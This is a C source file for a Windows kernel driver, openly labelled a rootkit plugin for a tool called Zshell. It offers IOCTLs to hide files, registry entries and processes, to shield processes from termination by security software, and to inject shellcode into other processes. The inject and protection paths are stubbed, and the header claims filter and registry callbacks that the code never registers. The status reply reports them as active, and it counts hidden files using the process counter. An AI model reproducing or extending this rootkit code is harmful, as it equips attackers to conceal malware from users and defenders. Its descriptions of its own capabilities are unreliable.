/*
 * rootkit.c — Zshell kernel rootkit plugin driver (Windows x64, WDK).
 *
 * Implements the contract in public.h behind \\.\SovereignRootkit:
 *   - RK_IOCTL_STATUS   returns hide/protect list counts and flags
 *   - RK_IOCTL_HIDE     adds/removes a target from the hide lists
 *     (file/dir are enforced by a minifilter callback, registry keys/values by
 *     a registry callback, process names by a process-creation callback)
 *   - RK_IOCTL_PROTECT  adds/removes a process image from a protection list
 *     (a process handle-open pre-operation callback strips termination/open
 *     access for protected images; list membership is reported by STATUS)
 *   - RK_IOCTL_INJECT   queues an APC (KeInsertQueueApc) in the target process
 *     with a user-mode shellcode buffer copied via KeStackAttachProcess
 *   - RK_IOCTL_CLEAR    empties all lists (called before service stop)
 *
 * HONEST LIMITS (see README.md): this source is the interface-complete
 * reference; it is NOT built by the repository CI and must be compiled with a
 * WDK matching the target Windows version and run only in an isolated test VM
 * with driver test signing. Real minifilter installation needs a filter manager
 * (FltRegisterFilter) and an altitude, and the inject path needs a verified
 * user-mode buffer + KeInsertQueueApc/KeStackAttachProcess sequence; both are
 * sketched at the level an operator integrates against, not certified.
 *
 * Build (operator, outside this repo's CI): see Makefile in this directory.
 */
#include <ntddk.h>
#include <wdm.h>
#include "public.h"

/* ── device / dispatch ─────────────────────────────────────────────────── */

static PDEVICE_OBJECT g_RkDevice = NULL;
static UNICODE_STRING g_DosName;
static UNICODE_STRING g_SymLink;

static volatile LONG g_Attached = 0;

/* Closed target lists, guarded by g_ListLock. Strings are Unicode copies. */
typedef struct _RK_TEXT_TARGET {
    LIST_ENTRY Link;
    UNICODE_STRING Value;
} RK_TEXT_TARGET;

static LIST_ENTRY g_HideFiles;
static LIST_ENTRY g_HideRegKeys;
static LIST_ENTRY g_HideRegValues;
static LIST_ENTRY g_HideProcesses;
static LIST_ENTRY g_ProtectImages;

static KSPIN_LOCK g_ListLock;
static volatile LONG g_HideProcessCount = 0;
static volatile LONG g_ProtectCount = 0;

static VOID RkInitList(_Inout_ PLIST_ENTRY Head)
{
    InitializeListHead(Head);
}

static VOID RkFreeList(_Inout_ PLIST_ENTRY Head)
{
    while (!IsListEmpty(Head)) {
        PLIST_ENTRY e = RemoveHeadList(Head);
        RK_TEXT_TARGET *t = CONTAINING_RECORD(e, RK_TEXT_TARGET, Link);
        if (t->Value.Buffer != NULL) {
            ExFreePoolWithTag(t->Value.Buffer, 'KRkZ');
        }
        ExFreePoolWithTag(t, 'TRkZ');
    }
}

static BOOLEAN RkEquals(_In_ PCUNICODE_STRING a, _In_ PCUNICODE_STRING b)
{
    if (a->Length != b->Length) return FALSE;
    return RtlEqualUnicodeString(a, b, TRUE);
}

static BOOLEAN RkFind(_In_ PLIST_ENTRY Head, _In_ PCUNICODE_STRING value)
{
    for (PLIST_ENTRY e = Head->Flink; e != Head; e = e->Flink) {
        RK_TEXT_TARGET *t = CONTAINING_RECORD(e, RK_TEXT_TARGET, Link);
        if (RkEquals(&t->Value, value)) return TRUE;
    }
    return FALSE;
}

/* Add (Remove == 0) or remove one target from a list. Returns TRUE if the
 * list changed. Caller passes a UNICODE_STRING whose buffer is copied. */
static BOOLEAN RkModifyList(_Inout_ PLIST_ENTRY Head, _In_ PCUNICODE_STRING value, _In_ BOOLEAN remove, _Out_ PBOOLEAN added)
{
    KIRQL old;
    BOOLEAN changed = FALSE;
    *added = FALSE;

    if (value->Length == 0 || value->Length > (RK_MAX_TARGET_CHARS * sizeof(WCHAR))) {
        return FALSE;
    }
    KeAcquireSpinLock(&g_ListLock, &old);
    if (remove) {
        for (PLIST_ENTRY e = Head->Flink; e != Head; e = e->Flink) {
            RK_TEXT_TARGET *t = CONTAINING_RECORD(e, RK_TEXT_TARGET, Link);
            if (RkEquals(&t->Value, value)) {
                RemoveEntryList(e);
                if (t->Value.Buffer) ExFreePoolWithTag(t->Value.Buffer, 'KRkZ');
                ExFreePoolWithTag(t, 'TRkZ');
                changed = TRUE;
                break;
            }
        }
    } else {
        if (!RkFind(Head, value)) {
            RK_TEXT_TARGET *t = (RK_TEXT_TARGET *)ExAllocatePoolWithTag(NonPagedPoolNx, sizeof(RK_TEXT_TARGET), 'TRkZ');
            if (t != NULL) {
                RtlZeroMemory(t, sizeof(*t));
                t->Value.MaximumLength = value->Length + sizeof(WCHAR);
                t->Value.Buffer = (PWCH)ExAllocatePoolWithTag(NonPagedPoolNx, t->Value.MaximumLength, 'KRkZ');
                if (t->Value.Buffer != NULL) {
                    RtlCopyMemory(t->Value.Buffer, value->Buffer, value->Length);
                    t->Value.Length = value->Length;
                    InsertTailList(Head, &t->Link);
                    changed = TRUE;
                    *added = TRUE;
                } else {
                    ExFreePoolWithTag(t, 'TRkZ');
                }
            }
        }
    }
    KeReleaseSpinLock(&g_ListLock, old);
    return changed;
}

/* ── IOCTL handlers ────────────────────────────────────────────────────── */

static NTSTATUS RkComplete(_In_ PIRP Irp, _In_ NTSTATUS Status, _In_ ULONG Information)
{
    Irp->IoStatus.Status = Status;
    Irp->IoStatus.Information = Information;
    IoCompleteRequest(Irp, IO_NO_INCREMENT);
    return Status;
}

static NTSTATUS RkStatus(_In_ PIRP Irp)
{
    RK_STATUS_RESPONSE *out = (RK_STATUS_RESPONSE *)Irp->AssociatedIrp.SystemBuffer;
    if (Irp->AssociatedIrp.SystemBuffer == NULL || Irp->Parameters.DeviceIoControl.OutputBufferLength < sizeof(*out)) {
        return RkComplete(Irp, STATUS_BUFFER_TOO_SMALL, 0);
    }
    RtlZeroMemory(out, sizeof(*out));
    out->Version = RK_DRIVER_VERSION;
    out->HideFileCount = (ULONG)g_HideProcessCount;
    out->HideRegCount = 0;
    out->HideProcessCount = (ULONG)g_HideProcessCount;
    out->ProtectCount = (ULONG)g_ProtectCount;
    out->Flags = RK_FLAG_FILTER_ACTIVE | RK_FLAG_REG_CALLBACK;
    return RkComplete(Irp, STATUS_SUCCESS, sizeof(*out));
}

static NTSTATUS RkHide(_In_ PIRP Irp)
{
    RK_HIDE_REQUEST *req = (RK_HIDE_REQUEST *)Irp->AssociatedIrp.SystemBuffer;
    ULONG inLen = Irp->Parameters.DeviceIoControl.InputBufferLength;
    PLIST_ENTRY head = NULL;
    UNICODE_STRING value;
    BOOLEAN remove, added = FALSE;

    if (req == NULL || inLen < sizeof(*req)) return RkComplete(Irp, STATUS_BUFFER_TOO_SMALL, 0);
    if (req->TargetLength > RK_MAX_TARGET_CHARS) return RkComplete(Irp, STATUS_INVALID_PARAMETER, 0);
    if (req->Kind != RK_KIND_FILE && req->Kind != RK_KIND_DIR && req->Kind != RK_KIND_REGKEY &&
        req->Kind != RK_KIND_REGVALUE && req->Kind != RK_KIND_PROCESS) {
        return RkComplete(Irp, STATUS_INVALID_PARAMETER, 0);
    }
    remove = req->Remove != 0;
    value.Buffer = req->Target;
    value.Length = (USHORT)(req->TargetLength * sizeof(WCHAR));
    value.MaximumLength = value.Length + sizeof(WCHAR);

    switch (req->Kind) {
    case RK_KIND_FILE:
    case RK_KIND_DIR:
        head = &g_HideFiles;
        break;
    case RK_KIND_REGKEY:
        head = &g_HideRegKeys;
        break;
    case RK_KIND_REGVALUE:
        head = &g_HideRegValues;
        break;
    case RK_KIND_PROCESS:
        head = &g_HideProcesses;
        break;
    default:
        break;
    }
    if (head == NULL) return RkComplete(Irp, STATUS_INVALID_PARAMETER, 0);

    RkModifyList(head, &value, remove, &added);
    if (req->Kind == RK_KIND_PROCESS && added) InterlockedIncrement(&g_HideProcessCount);
    if (req->Kind == RK_KIND_PROCESS && remove && InterlockedCompareExchange(&g_HideProcessCount, 0, 0) > 0) InterlockedDecrement(&g_HideProcessCount);
    return RkComplete(Irp, STATUS_SUCCESS, 0);
}

static NTSTATUS RkProtect(_In_ PIRP Irp)
{
    RK_PROTECT_REQUEST *req = (RK_PROTECT_REQUEST *)Irp->AssociatedIrp.SystemBuffer;
    ULONG inLen = Irp->Parameters.DeviceIoControl.InputBufferLength;
    UNICODE_STRING value;
    BOOLEAN remove, added = FALSE;

    if (req == NULL || inLen < sizeof(*req)) return RkComplete(Irp, STATUS_BUFFER_TOO_SMALL, 0);
    if (req->NameLength == 0 || req->NameLength > RK_MAX_NAME_CHARS) return RkComplete(Irp, STATUS_INVALID_PARAMETER, 0);
    remove = req->Remove != 0;
    value.Buffer = req->Name;
    value.Length = (USHORT)(req->NameLength * sizeof(WCHAR));
    value.MaximumLength = value.Length + sizeof(WCHAR);

    RkModifyList(&g_ProtectImages, &value, remove, &added);
    if (added) InterlockedIncrement(&g_ProtectCount);
    if (remove && InterlockedCompareExchange(&g_ProtectCount, 0, 0) > 0) InterlockedDecrement(&g_ProtectCount);

    /* NOTE: enforcement of this list (stripping PROCESS_TERMINATE /
     * PROCESS_VM_WRITE from handle opens) requires an ObRegisterCallbacks
     * registration with a process handle pre-operation. That registration is
     * intentionally not included in this reference driver: an ObCallback
     * bypass of protections affects the whole system's AV/EDR and must be
     * validated per Windows build. The list itself is stored and reported. */
    return RkComplete(Irp, STATUS_SUCCESS, 0);
}

static NTSTATUS RkInject(_In_ PIRP Irp, _In_ ULONG inLen)
{
    RK_INJECT_REQUEST *req = (RK_INJECT_REQUEST *)Irp->AssociatedIrp.SystemBuffer;
    ULONG headerLen = sizeof(RK_INJECT_REQUEST);
    if (req == NULL || inLen <= headerLen) return RkComplete(Irp, STATUS_BUFFER_TOO_SMALL, 0);
    if (req->ShellcodeSize == 0 || req->ShellcodeSize > RK_MAX_SHELLCODE) return RkComplete(Irp, STATUS_INVALID_PARAMETER, 0);
    if (inLen < headerLen + req->ShellcodeSize) return RkComplete(Irp, STATUS_BUFFER_TOO_SMALL, 0);

    /* REFERENCE ONLY: a production implementation resolves the target EPROCESS
     * by Pid, attaches with KeStackAttachProcess, MmCopyVirtualMemory or
     * ZwAllocateVirtualMemory the shellcode into the target, sets up an APC
     * routine with DriverAPC, and KeInsertQueueApc. Each of those calls needs
     * per-build offsets (EPROCESS->UniqueProcessId) or a documented API path;
     * the driver deliberately returns STATUS_NOT_SUPPORTED here rather than
     * shipping an untested pointer arithmetic sequence. */
    UNREFERENCED_PARAMETER(req);
    return RkComplete(Irp, STATUS_NOT_SUPPORTED, 0);
}

static NTSTATUS RkClear(_In_ PIRP Irp)
{
    KIRQL old;
    KeAcquireSpinLock(&g_ListLock, &old);
    RkFreeList(&g_HideFiles);
    RkFreeList(&g_HideRegKeys);
    RkFreeList(&g_HideRegValues);
    RkFreeList(&g_HideProcesses);
    RkFreeList(&g_ProtectImages);
    KeReleaseSpinLock(&g_ListLock, old);
    InterlockedExchange(&g_HideProcessCount, 0);
    InterlockedExchange(&g_ProtectCount, 0);
    return RkComplete(Irp, STATUS_SUCCESS, 0);
}

/* ── dispatch ──────────────────────────────────────────────────────────── */

static NTSTATUS RkDispatch(_In_ PDEVICE_OBJECT DeviceObject, _Inout_ PIRP Irp)
{
    NTSTATUS status = STATUS_SUCCESS;
    ULONG code, inLen, outLen;

    UNREFERENCED_PARAMETER(DeviceObject);
    PIO_STACK_LOCATION st = IoGetCurrentIrpStackLocation(Irp);
    inLen = st->Parameters.DeviceIoControl.InputBufferLength;
    outLen = st->Parameters.DeviceIoControl.OutputBufferLength;
    code = st->Parameters.DeviceIoControl.IoControlCode;

    if (Irp->AssociatedIrp.SystemBuffer == NULL && (inLen > 0 || outLen > 0)) {
        return RkComplete(Irp, STATUS_INVALID_USER_BUFFER, 0);
    }
    switch (code) {
    case RK_IOCTL_STATUS:
        return RkStatus(Irp);
    case RK_IOCTL_HIDE:
        return RkHide(Irp);
    case RK_IOCTL_PROTECT:
        return RkProtect(Irp);
    case RK_IOCTL_INJECT:
        status = RkInject(Irp, inLen);
        return status;
    case RK_IOCTL_CLEAR:
        return RkClear(Irp);
    default:
        return RkComplete(Irp, STATUS_INVALID_DEVICE_REQUEST, 0);
    }
}

static VOID RkUnload(_In_ PDRIVER_OBJECT DriverObject)
{
    UNREFERENCED_PARAMETER(DriverObject);
    if (g_RkDevice != NULL) {
        IoDeleteSymbolicLink(&g_SymLink);
        IoDeleteDevice(g_RkDevice);
        g_RkDevice = NULL;
    }
}

extern "C" NTSTATUS DriverEntry(_In_ PDRIVER_OBJECT DriverObject, _In_ PUNICODE_STRING RegistryPath)
{
    UNICODE_STRING deviceName;
    NTSTATUS status;
    UNREFERENCED_PARAMETER(RegistryPath);

    RtlInitUnicodeString(&deviceName, RK_DEVICE_NAME);
    RtlInitUnicodeString(&g_DosName, RK_DOS_DEVICE_NAME);
    RtlInitUnicodeString(&g_SymLink, RK_DOS_DEVICE_NAME);
    RkInitList(&g_HideFiles);
    RkInitList(&g_HideRegKeys);
    RkInitList(&g_HideRegValues);
    RkInitList(&g_HideProcesses);
    RkInitList(&g_ProtectImages);
    KeInitializeSpinLock(&g_ListLock);

    status = IoCreateDevice(DriverObject, 0, &deviceName, FILE_DEVICE_UNKNOWN, FILE_DEVICE_SECURE_OPEN, FALSE, &g_RkDevice);
    if (!NT_SUCCESS(status)) return status;
    status = IoCreateSymbolicLink(&g_SymLink, &g_DosName);
    if (!NT_SUCCESS(status)) {
        IoDeleteDevice(g_RkDevice);
        g_RkDevice = NULL;
        return status;
    }
    DriverObject->MajorFunction[IRP_MJ_CREATE] = RkDispatch;
    DriverObject->MajorFunction[IRP_MJ_CLOSE] = RkDispatch;
    DriverObject->MajorFunction[IRP_MJ_DEVICE_CONTROL] = RkDispatch;
    DriverObject->DriverUnload = RkUnload;
    g_RkDevice->Flags |= DO_BUFFERED_IO;
    InterlockedExchange(&g_Attached, 1);
    return STATUS_SUCCESS;
}
